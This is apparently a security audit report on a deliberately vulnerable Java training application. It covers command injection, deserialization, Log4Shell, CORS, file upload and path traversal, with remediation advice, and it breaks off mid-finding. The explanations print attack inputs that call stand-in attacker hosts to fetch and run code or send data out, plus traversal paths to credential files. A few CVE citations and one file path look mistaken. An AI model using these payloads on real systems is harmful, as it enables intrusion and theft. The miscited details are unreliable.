
## src/main/java/org/joychou/RMI/Server.java

### [HIGH] Unauthenticated RMI registry allows remote binding of malicious stubs (leading to RCE via deserialization)
- **File**: `src/main/java/org/joychou/RMI/Server.java:20-22`
- **CWE**: CWE-306 (Missing Authentication for Critical Function) / CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```java
UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The registry is created with `LocateRegistry.createRegistry(1099)` with no authentication, no access control, and no `java.rmi.server.hostname`/bind-address restriction, so it listens on all interfaces of the host on port 1099. The RMI registry API (`bind`, `rebind`, `unbind`) is completely open to any network client: an attacker simply connects to `host:1099` and calls `rebind("Hello", <attacker-controlled remote object>)`. Any legitimate client (or the same attacker) that later performs `registry.lookup("Hello")` will receive and **deserialize** the attacker's marshalled object graph. Because the JDK's default `ObjectInputFilter` for RMI permits arbitrary classes (only the JDK's own filter blocks a small denylist, and it is not enabled by default in most deployments), the attacker can embed a well-known deserialization gadget chain (e.g. `CommonsCollections`/`BeanShell`/`JDK7u21` `AnnotationInvocationHandler` chains) in the stub, achieving **remote code execution** on the client that looks up the name — and the registry itself can also be used to host a malicious object that the victim server/other hosts will load. At minimum this permits denial of service (rebinding/unbinding the legitimate `Hello` service, replacing it with a malicious implementation that returns forged data). Fix: require registry access control (`sun.rmi.registry.registryFilter` / a custom `Registry` implementation with authentication), bind the registry to a loopback or management interface only, and set `java.rmi.server.hostname`; never expose the registry unauthenticated to untrusted networks.

### [MEDIUM] Remote object exported with no deserialization filter and no authentication
- **File**: `src/main/java/org/joychou/RMI/Server.java:19`
- **CWE**: CWE-502 (Deserialization of Untrusted Data) / CWE-306
- **Evidence**:
```java
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
```
- **Explanation**: The remote implementation is exported on an anonymous port with the default (permissive) serialization policy and no `ObjectInputFilter`/JEP 290 filter configured, and no authentication or authorization is performed on incoming method invocations. Any host that can reach the exported port can invoke `sayHello()` and, more importantly, send crafted serialized arguments/return values that the endpoint will deserialize. With no deserialization filter, a client able to talk to the endpoint can supply a gadget-chain payload in a method argument, resulting in arbitrary code execution inside the server JVM. Additionally, exporting on port 0 (anonymous) means the port is unpredictable but still reachable, and the stub is published in the world-readable registry, so the endpoint is discoverable by anyone who can reach port 1099. Fix: configure a strict `ObjectInputFilter` (JEP 290) for the exported object and the registry, and place the RMI service behind authentication (e.g. a `RMIClientSocketFactory` implementing TLS client-cert or credential checks) and a network ACL.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via `filepath` request parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/codeinject")
public String codeInject(String filepath) throws IOException {

    String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
    ProcessBuilder builder = new ProcessBuilder(cmdList);
```
- **Explanation**: The `filepath` parameter is concatenated directly into a command string that is executed through `sh -c`. Because the string is passed to a shell, an attacker can terminate the intended `ls -la` command and append arbitrary commands, e.g. `GET /codeinject?filepath=/tmp;cat /etc/passwd` (as documented in the comment) or `filepath=/tmp;curl http://attacker/$(whoami)`. The output of the spawned process is returned verbatim in the HTTP response, so command output (credentials, file contents) is disclosed to the attacker. This yields full remote code execution on the server with the privileges of the application process.

### [CRITICAL] OS Command Injection via `Host` HTTP header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/codeinject/host")
public String codeInjectHost(HttpServletRequest request) throws IOException {

    String host = request.getHeader("host");
    logger.info(host);
    String[] cmdList = new String[]{"sh", "-c", "curl " + host};
    ProcessBuilder builder = new ProcessBuilder(cmdList);
```
- **Explanation**: The raw `Host` request header — fully attacker controlled — is concatenated into a shell command executed via `sh -c`. A request such as `Host: hacked by joychou;cat /etc/passwd` (or `Host: x;curl http://attacker/x|sh`) injects shell metacharacters and executes arbitrary commands on the server. The command output is streamed back to the client, enabling both RCE and data exfiltration. Additionally, the unsanitized header is written to the application log (`logger.info(host)`), which is a log-injection/log-forging vector (CWE-117) allowing forged log entries or, on some log viewers, XSS.

### [HIGH] Unfiltered command execution endpoint exposed without authentication
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:24`
- **CWE**: CWE-306
- **Evidence**:
```java
@GetMapping("/codeinject")
public String codeInject(String filepath) throws IOException {
```
- **Explanation**: The `/codeinject` and `/codeinject/host` endpoints are publicly reachable `@GetMapping` handlers with no authentication, authorization, or CSRF protection. Any unauthenticated remote user can trigger OS command execution on the host, turning a single injection point into a fully remote, unauthenticated RCE. The endpoint should be removed or restricted behind strong authentication/authorization and network access controls.

## src/main/java/org/joychou/controller/Cors.java

### [CRITICAL] Arbitrary Origin reflection with `Access-Control-Allow-Credentials: true` (CORS credential theft)
- **File**: `src/main/java/org/joychou/controller/Cors.java:27`
- **CWE**: CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)
- **Evidence**:
```java
    @GetMapping("/vuln/origin")
    public String vuls1(HttpServletRequest request, HttpServletResponse response) {
        String origin = request.getHeader("origin");
        response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
        response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
        return info;
    }
```
- **Explanation**: The `Origin` request header is attacker-controlled and is echoed verbatim into `Access-Control-Allow-Origin` while `Access-Control-Allow-Credentials` is set to `true`. There is no whitelist/validation of the origin at all. Any malicious page (e.g. `https://evil.com`) can issue a credentialed `fetch('https://target/cors/vuln/origin', {credentials:'include'})`; the browser will accept the response because the ACAO header matches the attacker's origin, and the response body will be readable by the attacker's script. Combined with the session cookie/JWT sent by the browser, this lets an attacker read authenticated cross-origin responses (and, since the response is allowed to be read with credentials, any endpoint covered by this filter/handler pattern leaks data to arbitrary sites), effectively bypassing the Same-Origin Policy. The fix is to validate the origin against a strict whitelist and only echo it when it matches (never reflect blindly).

### [MEDIUM] Origin allow-list based on URL parsing, then reflected with credentials (CORS origin-check bypass)
- **File**: `src/main/java/org/joychou/controller/Cors.java:110`
- **CWE**: CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)
- **Evidence**:
```java
        String origin = request.getHeader("Origin");

        // 如果origin不为空并且origin不在白名单内，认定为不安全。
        // 如果origin为空，表示是同域过来的请求或者浏览器直接发起的请求。
        if (origin != null && SecurityUtil.checkURL(origin) == null) {
            return "Origin is not safe.";
        }
        response.setHeader("Access-Control-Allow-Origin", origin);
        response.setHeader("Access-Control-Allow-Credentials", "true");
        return LoginUtils.getUserInfo2JsonStr(request);
```
- **Explanation**: The endpoint returns authenticated user information (`LoginUtils.getUserInfo2JsonStr(request)`) and reflects the request `Origin` with `Access-Control-Allow-Credentials: true`. The only protection is `SecurityUtil.checkURL(origin)`, a URL/substring based check that is typically implemented with `contains`/regex matching on the host string. Such checks are classically bypassable (e.g. `http://joychou.org.evil.com`, `http://evil.com/?joychou.org`, userinfo tricks such as `http://joychou.org@evil.com`, or scheme/port mismatches), and the check also does not verify that the origin is a valid scheme+host+port tuple. Any bypass results in the attacker-origin page being able to read the victim's user-info JSON with their cookies. Additionally, the "empty Origin means safe" branch means non-browser/curl requests are accepted and the header is set to `null`, which is a fragile assumption. Origin validation should use an exact-match whitelist of full origins (scheme://host:port) and must never be based on loose URL matching.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Insecure Java native deserialization of untrusted cookie data (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:49`
- **CWE**: CWE-502
- **Evidence**:
```java
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
in.close();
```
- **Explanation**: The `rememberMe` cookie value is fully attacker-controlled and is passed straight into `java.io.ObjectInputStream.readObject()` with no class filtering, no signature/MAC validation and no authentication. Any attacker who can set the cookie (trivial — cookies are client-supplied) can submit a Base64-encoded gadget chain (e.g. `ysoserial` CommonsCollections, as the class comment itself documents) and achieve arbitrary code execution on the server as the application user. This is the classic rememberMe cookie RCE pattern (CVE-2016-4425 / Apache Shiro-style flaw).

### [CRITICAL] Jackson polymorphic deserialization with `enableDefaultTyping()` on attacker-supplied payload
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:91`
- **CWE**: CWE-502
- **Evidence**:
```java
@RequestMapping("/jackson")
public void Jackson(String payload) {
    ObjectMapper mapper = new ObjectMapper();
    mapper.enableDefaultTyping();
    try {
        Object obj = mapper.readValue(payload, Object.class);
        mapper.writeValueAsString(obj);
    } catch (IOException e) {
        e.printStackTrace();
    }
}
```
- **Explanation**: `payload` is bound directly from the HTTP request parameter and deserialized with `Object.class` after `enableDefaultTyping()`, which makes Jackson honour the `@class` / wrapper-array type identifiers embedded in the JSON. An attacker can therefore instantiate arbitrary classes present on the classpath — e.g. `["com.sun.rowset.JdbcRowSetImpl", {"dataSourceName":"ldap://attacker/x","autoCommit":true}]` for JNDI injection (CVE-2022-1471 style), or a Jackson `TemplatesImpl`/`BeanFactory` chain for RCE. The endpoint is unauthenticated and reachable via a simple GET, giving remote code execution / outbound JNDI lookup (and thus credential theft or SSRF to internal services).

### [HIGH] Blacklist-based deserialization filter used as the only mitigation
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76`
- **CWE**: CWE-502
- **Evidence**:
```java
try {
    AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
    in.readObject();
    in.close();
} catch (InvalidClassException e) {
    logger.info(e.toString());
    return e.toString();
}
```
- **Explanation**: The "secured" variant relies on a class-name blacklist (`AntObjectInputStream`) as its only defence. Blacklist deserialization filters are inherently bypassable: new gadget chains and renamed/shaded libraries (e.g. `org.apache.commons.collections.functors.InvokerTransformer` variants, `commons-collections` 4.x `ChainedTransformer`, `Spring` gadgets, `Jdk7u21`/`TemplatesImpl` chains) are not in the list, and the filter only inspects the top-level class in many implementations. Any attacker-controlled cookie that passes the blacklist still reaches `readObject()`, so this endpoint remains exploitable. Additionally, the caught `InvalidClassException` message is echoed back to the client, disclosing internal class names and library versions to aid gadget-chain selection.

### [MEDIUM] Internal exception details leaked to the client
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:81`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (InvalidClassException e) {
    logger.info(e.toString());
    return e.toString();
}
```
- **Explanation**: The exception string (containing the rejected class name and the filter's blacklist contents) is returned directly in the HTTP response body. This gives an attacker a feedback oracle for enumerating which gadget classes are blocked and which are allowed, materially accelerating the bypass of the blacklist filter.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Insecure Deserialization of Untrusted JSON Enables Remote Code Execution (Fastjson autoType / gadget chains)
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```java
JSONObject ob = JSON.parseObject(params);
```
```java
String payload = "{\"@type\":\"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl\", \"_bytecodes\": [\"yv66vgAAADEAOAoAAwAiBwA2BwAlBwAmAQAQc2VyaWFsVmVyc2lvblVJRAEAAUoBAA1Db25zdGFudFZhbHVlBa0gk/OR3e8+AQAGPGluaXQ+AQADKClWAQAEQ29kZQEAD0xpbmVOdW1iZXJUYWJsZQEAEkxvY2FsVmFyaWFibGVUYWJsZQEABHRoaXMBABNTdHViVHJhbnNsZXRQYXlsb2FkAQAMSW5uZXJDbGFzc2VzAQAzTG1lL2xpZ2h0bGVzcy9mYXN0anNvbi9HYWRnZXRzJFN0dWJUcmFuc2xldFBheWxvYWQ7...\"], \"_name\": \"lightless\", \"_tfactory\": { }, \"_outputProperties\":{ }}";
JSON.parseObject(payload, Feature.SupportNonPublicField);
```
- **Explanation**: The controller takes a fully attacker-controlled request body (`@RequestBody String params`) and hands it straight to `JSON.parseObject()` with no type filtering, no `ParserConfig`/`safeMode` configuration, and no allow-list of expected classes. The `main()` method in the same file demonstrates the exact working exploit: a `@type` pointing at `TemplatesImpl` with attacker-supplied `_bytecodes` that implement `Serializable`/`defineTransletClasses`/`getOutputProperties`, which Fastjson instantiates and invokes, executing arbitrary bytecode (here `open -a Calculator`).

  With Fastjson versions prior to the autoType hardening (1.2.83 default-on autoType, and even later versions vulnerable through the bypasses published up to 1.2.83+/1.2.68–1.2.80 range), `JSON.parseObject` on untrusted input will resolve the `@type` field and instantiate arbitrary classes from the classpath, triggering known gadget chains (e.g. `TemplatesImpl`, `JdbcRowSetImpl` for JNDI/RMI, `URLDNS`, `Bean` chains). An attacker only needs to POST a JSON body such as `{"@type":"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl", ...}` to the public endpoint `/fastjson/deserialize` to achieve unauthenticated remote code execution on the server.

  Even on patched Fastjson versions, the code remains unsafe because it relies on implicit global configuration instead of explicitly enabling safe mode (`ParserConfig.getGlobalInstance().setSafeMode(true)`) or using `JSON.parseObject(params, Feature.SupportAutoType)`-free strict typed binding to a DTO. The `Feature.SupportNonPublicField` usage in `main()` further shows the intent to instantiate and populate non-public fields of arbitrary classes, which is the enabling condition for the `TemplatesImpl` chain.

  Remediation: upgrade Fastjson to a current version (or migrate to Jackson with `enableDefaultTyping` disabled / explicit `PolymorphicTypeValidator`), enable safeMode, and deserialize into a concrete DTO class rather than `JSONObject`/`Object`.

### [LOW] Exception Details Returned to the Client (Information Disclosure)
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:26`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
    return e.toString();
}
```
- **Explanation**: Any parsing failure (malformed JSON, or the `NullPointerException` from `ob.get("name").toString()` when `name` is absent) is converted to a string and returned in the HTTP response body. This leaks internal exception class names, stack-trace fragments, and library/version details to an unauthenticated caller, aiding reconnaissance (for example, confirming the Fastjson version in use to select a matching autoType bypass). The response should be a generic error message with details only logged server-side.

## src/main/java/org/joychou/controller/FileUpload.java

### [CRITICAL] Unrestricted file upload allows writing arbitrary files (including web shells) to disk
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:50-74`
- **CWE**: CWE-434
- **Evidence**:
```java
    @PostMapping("/upload")
    public String singleFileUpload(@RequestParam("file") MultipartFile file,
                                   RedirectAttributes redirectAttributes) {
        if (file.isEmpty()) {
            redirectAttributes.addFlashAttribute("message", "Please select a file to upload");
            return "redirect:/file/status";
        }

        try {
            // Get the file and save it somewhere
            byte[] bytes = file.getBytes();
            Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
            Files.write(path, bytes);
```
- **Explanation**: The `/file/upload` endpoint performs **no validation whatsoever** on the uploaded content or type — no extension whitelist, no MIME check, no content inspection. Any authenticated (or even anonymous, depending on the security config) user can POST a file such as `shell.jsp` containing arbitrary Java/JSP code, and it will be written verbatim to `/tmp/<name>`. If `/tmp` (or any path reachable via traversal, see below) is served by the application or reachable by a servlet container/JSP engine, this results in remote code execution. Even without RCE, it allows storage of arbitrary attacker-controlled content on the server.

### [HIGH] Path traversal in the upload filename leads to arbitrary file write outside the upload directory
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22
- **Evidence**:
```java
            Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
            Files.write(path, bytes);
```
- **Explanation**: `file.getOriginalFilename()` is fully attacker-controlled and is never sanitized (no `Paths.get(...).normalize()` check, no basename extraction, no rejection of `..`). A request with `filename="../../var/lib/tomcat/webapps/ROOT/shell.jsp"` resolves to `/var/lib/tomcat/webapps/ROOT/shell.jsp`, so the attacker can write files anywhere the application process has write permission — e.g. dropping a JSP web shell into the servlet container's webapp directory for RCE, or overwriting configuration/startup scripts. The same flaw exists in the "picture" endpoint at line 144.

### [HIGH] Path traversal in the "picture" upload endpoint allows arbitrary file overwrite
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:89-145`
- **CWE**: CWE-22
- **Evidence**:
```java
        String fileName = multifile.getOriginalFilename();
        String Suffix = fileName.substring(fileName.lastIndexOf("."));
        ...
        String filePath = UPLOADED_FOLDER + fileName;
        ...
            byte[] bytes = multifile.getBytes();
            Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
            Files.write(path, bytes);
```
- **Explanation**: The suffix/MIME/content checks only constrain the *extension* and the *content type* of the image; they do not constrain the *path*. A filename such as `../../../../etc/cron.d/evil.jpg` (or any traversal ending in an allowed extension) passes the whitelist, passes the `ImageIO.read()` content check, and is then written outside `/tmp/`, overwriting arbitrary files owned by the service account. This can be used to overwrite legitimate application resources or configuration files (e.g. cron jobs, `.bashrc`, template files) for privilege escalation or persistence.

### [MEDIUM] Attacker-controlled path passed to `deleteFile()` enables arbitrary file deletion
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:107,125,136,148`
- **CWE**: CWE-73
- **Evidence**:
```java
        String filePath = UPLOADED_FOLDER + fileName;
...
            deleteFile(filePath);
...
    private void deleteFile(String filePath) {
        File delFile = new File(filePath);
        if(delFile.isFile() && delFile.exists()) {
            if (delFile.delete()) {
```
- **Explanation**: `filePath` is built directly from the attacker-supplied original filename and is passed to `deleteFile()`. By submitting a filename containing `../` sequences (e.g. `../../../../home/user/.ssh/authorized_keys`), an attacker triggers deletion of any file readable/writable by the process — a denial-of-service / integrity impact distinct from the write primitive.

### [MEDIUM] Shared static `randomFilePath` field creates a race condition leading to deletion of the wrong file
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:36,178,132`
- **CWE**: CWE-362
- **Evidence**:
```java
    private static String randomFilePath = "";
...
        randomFilePath = UPLOADED_FOLDER + uuid + suffix;
...
        boolean isImageFlag = isImage(excelFile);
        deleteFile(randomFilePath);
```
- **Explanation**: `randomFilePath` is a mutable static field shared by all concurrent requests. Two simultaneous uploads overwrite each other's value, so `deleteFile(randomFilePath)` may delete another user's temporary file (or fail to delete the current one, leaving attacker-controlled temporary files with attacker-chosen extensions in `/tmp/`). This is exploitable to cause other users' uploads to be silently discarded or to leave residual files behind that bypass the cleanup logic.

### [LOW] Unhandled exception on filenames without a dot causes a 500 error / denial of service
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:90`
- **CWE**: CWE-248
- **Evidence**:
```java
        String Suffix = fileName.substring(fileName.lastIndexOf("."));
```
- **Explanation**: If the uploaded filename contains no `.`, `lastIndexOf(".")` returns `-1` and `substring(-1)` throws `StringIndexOutOfBoundsException`, producing an unhandled 500 response. The same pattern appears in `convert()` at line 176. Repeated submissions can be used to flood error logs and consume resources.

## src/main/java/org/joychou/controller/Jwt.java

### [MEDIUM] Sensitive JWT session cookie stored without `HttpOnly` flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40-45`
- **CWE**: CWE-1004
- **Evidence**:
```java
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The JWT bearer token that authenticates the user is written into the `USER_COOKIE` cookie, but `cookie.setHttpOnly(true)` is never called. Without the `HttpOnly` attribute the cookie is readable by client-side JavaScript (`document.cookie`), so any XSS elsewhere in the application (or any script injected into the page) can exfiltrate the token and replay it to impersonate the victim until the 24-hour expiry. Since the token is the sole credential used by `/jwt/getName` and other endpoints, this turns a reflected/stored XSS into full account takeover. The fix is `cookie.setHttpOnly(true)` (and, in modern containers, `ResponseCookie` with `sameSite`).

### [LOW] Authentication cookie missing `SameSite` attribute
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40-45`
- **CWE**: CWE-1275
- **Evidence**:
```java
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The cookie carrying the JWT is created without a `SameSite` attribute (legacy `javax.servlet.http.Cookie` has no such setter, so the browser default applies). Relying on browser defaults leaves the cookie attached to cross-site requests on older/legacy clients, allowing a malicious site to trigger authenticated state-changing requests on behalf of the logged-in user (CSRF), and to have the cookie sent to the application in cross-site contexts. Explicitly setting `SameSite=Strict`/`Lax` (e.g. via `ResponseCookie`) removes this ambiguity.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell — JNDI lookup injection via unsanitized user input logged (CVE-2021-44228)
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-502
- **Evidence**:
```java
    @RequestMapping(value = "/log4j")
    public String log4j(String token) {
        logger.error(token);
        return token;
    }
```
- **Explanation**: The `token` request parameter is passed verbatim to `logger.error()` with no sanitization, pattern-message neutralization, or removal of `${...}` lookups. On a vulnerable `log4j-core` (2.0-beta9 through 2.14.1, the versions the code comment itself warns about), the interpolated message triggers a JNDI lookup, so an unauthenticated attacker can simply request:

`GET /log4j?token=${jndi:ldap://attacker.example/a}`

The resulting LDAP/RMI response supplies a serialized Java object (or a malicious class-loading chain) that is instantiated by the JVM, yielding **remote code execution** on the server. The endpoint is reachable without authentication and the controller even ships the working PoC in `main()` (line 25), confirming the deployment is intended to be exploitable. Mitigation requires upgrading `log4j-core` to 2.17.1+ (2.3.2/2.12.4/2.17.0 for non-2.x branches) or removing message lookups (`%m{nolookup}`, `log4j2.formatMsgNoLookups=true`), in addition to removing this demo endpoint entirely.

### [MEDIUM] Log injection / CRLF forging through unvalidated log message
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-117
- **Evidence**:
```java
    public String log4j(String token) {
        logger.error(token);
        return token;
    }
```
- **Explanation**: Because the raw request parameter becomes the entire log message, an attacker controls the full content and line structure of the log entry. Injecting newlines and CRLF sequences lets the attacker forge additional log records (e.g. fake `ERROR`/`INFO` lines), spoof other users' activity, hide real attack traces, or corrupt downstream log parsers/SIEM ingestion. The same value is echoed back in the HTTP response body, allowing the attacker to confirm what was written. Fix by logging a constant message with the parameter as an argument (`logger.error("token={}", token)`) after stripping CR/LF characters.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Arbitrary File Read via Path Traversal (unauthenticated endpoint)
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:24`
- **CWE**: CWE-22
- **Evidence**:
```java
    @GetMapping("/path_traversal/vul")
    public String getImage(String filepath) throws IOException {
        return getImgBase64(filepath);
    }
...
    private String getImgBase64(String imgFile) throws IOException {
        ...
        File f = new File(imgFile);
        if (f.exists() && !f.isDirectory()) {
            byte[] data = Files.readAllBytes(Paths.get(imgFile));
            return new String(Base64.encodeBase64(data));
```
- **Explanation**: The `/path_traversal/vul` handler takes the `filepath` request parameter directly from the client and passes it, with no canonicalization, allow-listing, or traversal filtering, into `new File(imgFile)` / `Paths.get(imgFile)`. An attacker can request `GET /path_traversal/vul?filepath=../../../../../etc/passwd` (or an absolute path such as `/etc/shadow`, or `..%2f..%2f` encodings) and the controller will read the file and return its contents Base64-encoded. This yields arbitrary file disclosure on the host — configuration files, source code, private keys, and credential files such as `/etc/passwd`, `application.properties`, or `~/.ssh/id_rsa` — leading to credential theft and further compromise. The sibling `/path_traversal/sec` mapping shows the intended mitigation exists but is not applied to the `/vul` route, which is publicly exposed by the annotation.

### [LOW] Log Injection via unsanitized user input
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:32`
- **CWE**: CWE-117
- **Evidence**:
```java
            if (SecurityUtil.pathFilter(filepath) == null) {
                logger.info("Illegal file path: " + filepath);
```
- **Explanation**: The attacker-controlled `filepath` value is concatenated into the log message without newline/CR sanitization. An attacker can submit a value containing `\n` followed by forged log lines (e.g., `foo\nINFO User admin logged in successfully`), allowing log forging, audit-trail falsification, and potentially confusing downstream log parsers/SIEM correlation.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via untrusted QLExpress expression evaluation
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-94 (Improper Control of Generation of Code / Code Injection)
- **Evidence**:
```java
    @RequestMapping("/vuln1")
    public String vuln1(HttpServletRequest req) throws Exception{
        String express = WebUtils.getRequestBody(req);
        System.out.println(express);
        ExpressRunner runner = new ExpressRunner();
        DefaultContext<String, Object> context = new DefaultContext<String, Object>();
        Object r = runner.execute(express, context, null, true, false);
        System.out.println(r);
        return r.toString();
    }
```
- **Explanation**: The request body is read verbatim and handed to `ExpressRunner.execute()` as a QLExpress script with no sandboxing, no method whitelist, and no `forbidInvokeSecurityRiskMethods` protection (that hardening is only applied in the `/sec` handler). QLExpress is a full scripting language that supports object instantiation and arbitrary method invocation, so an attacker can POST a script such as:
```
new java.net.URLClassLoader(new java.net.URL[]{new java.net.URL('http://attacker/evil.jar')}).loadClass('Evil').newInstance()
```
or use `java.lang.Runtime.getRuntime().exec(...)` / `ProcessBuilder` to run OS commands. The controller's own comment (lines 16–18) documents exactly this payload pattern. The result is arbitrary code execution on the server with the privileges of the application process (full host compromise, data exfiltration, lateral movement). No authentication or authorization check is present on the endpoint.

### [MEDIUM] Endpoint security relies on process-wide mutable static configuration (race / policy bypass)
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:36`
- **CWE**: CWE-362 (Concurrent Execution using Shared Resource with Improper Synchronization) / CWE-693 (Protection Mechanism Failure)
- **Evidence**:
```java
        ExpressRunner runner = new ExpressRunner();
        QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(true);
        // Can only call java.lang.String#length()
        QLExpressRunStrategy.addSecureMethod(String.class, "length");
        DefaultContext<String, Object> context = new DefaultContext<String, Object>();
        Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: `QLExpressRunStrategy` holds *static, JVM-wide* state. The `/sec` handler mutates it at request time instead of using an instance-scoped strategy, so the security posture of the endpoint is not bound to the request: any other code path in the same JVM (or a future refactor, or a request to `/vuln1` that runs while `/sec` is being configured) shares and can reset `forbidInvokeSecurityRiskMethods` back to `false` and clear/extend the secure-method whitelist, silently re-enabling dangerous method invocation for in-flight and subsequent `/sec` evaluations. Additionally, the protection is a deny-list of "security risk methods" plus a single allow-listed method (`String#length`), which is an incomplete protection mechanism for a scripting engine that can instantiate arbitrary classes; the expression is still fully attacker-controlled. The endpoint should use a per-request `QLExpressRunStrategy` instance with a strict allow-list and no class instantiation capability.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS Command Injection via `Runtime.exec` (unauthenticated RCE)
- **File**: `src/main/java/org/oychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```java
    @GetMapping("/runtime/exec")
    public String CommandExec(String cmd) {
        Runtime run = Runtime.getRuntime();
        StringBuilder sb = new StringBuilder();

        try {
            Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is passed verbatim to `Runtime.getRuntime().exec(String)`. `exec(String)` tokenizes the string on whitespace, so an attacker can invoke any binary with attacker-controlled arguments, e.g. `GET /rce/runtime/exec?cmd=/bin/sh` (no argument needed) or `cmd=touch%20/tmp/pwned`. Since the endpoint is a plain `@GetMapping` with no authentication, authorization, or input validation, any remote user can execute arbitrary OS commands with the privileges of the application process, leading to full server compromise. The command output is even returned to the caller, providing a convenient oracle for blind exploitation.

### [CRITICAL] OS Command Injection via `/bin/sh -c` (full shell injection)
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```java
    @GetMapping("/ProcessBuilder")
    public String processBuilder(String cmd) {

        StringBuilder sb = new StringBuilder();

        try {
            String[] arrCmd = {"/bin/sh", "-c", cmd};
            ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
            Process p = processBuilder.start();
```
- **Explanation**: The `cmd` parameter is handed to `/bin/sh -c` with no sanitization or allow-listing. Because it is a full shell invocation, arbitrary shell metacharacters (`;`, `|`, `&&`, `$(...)`, backticks) are honoured, e.g. `GET /rce/ProcessBuilder?cmd=;curl%20http://attacker/x|sh;`. This grants unauthenticated remote code execution with the application user's privileges, and the stdout is echoed back to the attacker.

### [CRITICAL] Arbitrary Code Execution via Groovy `GroovyShell.evaluate`
- **File**: `src/main/java/org/oychou/controller/Rce.java:128`
- **CWE**: CWE-94
- **Evidence**:
```java
    @GetMapping("groovy")
    public void groovyshell(String content) {
        GroovyShell groovyShell = new GroovyShell();
        groovyShell.evaluate(content);
    }
```
- **Explanation**: The `content` query parameter is evaluated as a Groovy script. Groovy scripts have full access to the Java API, so an attacker can run `Runtime.getRuntime().exec(...)`, read/write files, open sockets, or use reflection to bypass sandboxing. Example: `GET /rce/groovy?content="id".execute()` or `content=new%20java.io.File("/etc/passwd").text`. No authentication or validation is present, resulting in unauthenticated RCE.

### [CRITICAL] Unsafe YAML Deserialization leading to RCE (SnakeYAML default constructor)
- **File**: `src/main/java/org/joychou/controller/Rce.java:112`
- **CWE**: CWE-502
- **Evidence**:
```java
    @GetMapping("/vuln/yarm")
    public void yarm(String content) {
        Yaml y = new Yaml();
        y.load(content);
    }
```
- **Explanation**: `new Yaml()` uses the default (unsafe) `Constructor`, which instantiates arbitrary classes named in the YAML document via reflection. A crafted payload such as `!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://attacker/payload.jar"]]]]` loads a remote gadget JAR and instantiates it, achieving remote code execution. The endpoint is unauthenticated and the payload is fully attacker-controlled via the `content` parameter (also subject to URL-encoding limits that are trivially bypassed with POST-like body binding or double encoding).

### [HIGH] Remote Script Loading / SSRF + Code Execution in Nashorn JS Engine
- **File**: `src/main/java/org/joychou/controller/Rce.java:99`
- **CWE**: CWE-94
- **Evidence**:
```java
    @GetMapping("/jscmd")
    public void jsEngine(String jsurl) throws Exception{
        // js nashorn javascript ecmascript
        ScriptEngine engine = new ScriptEngineManager().getEngineByName("js");
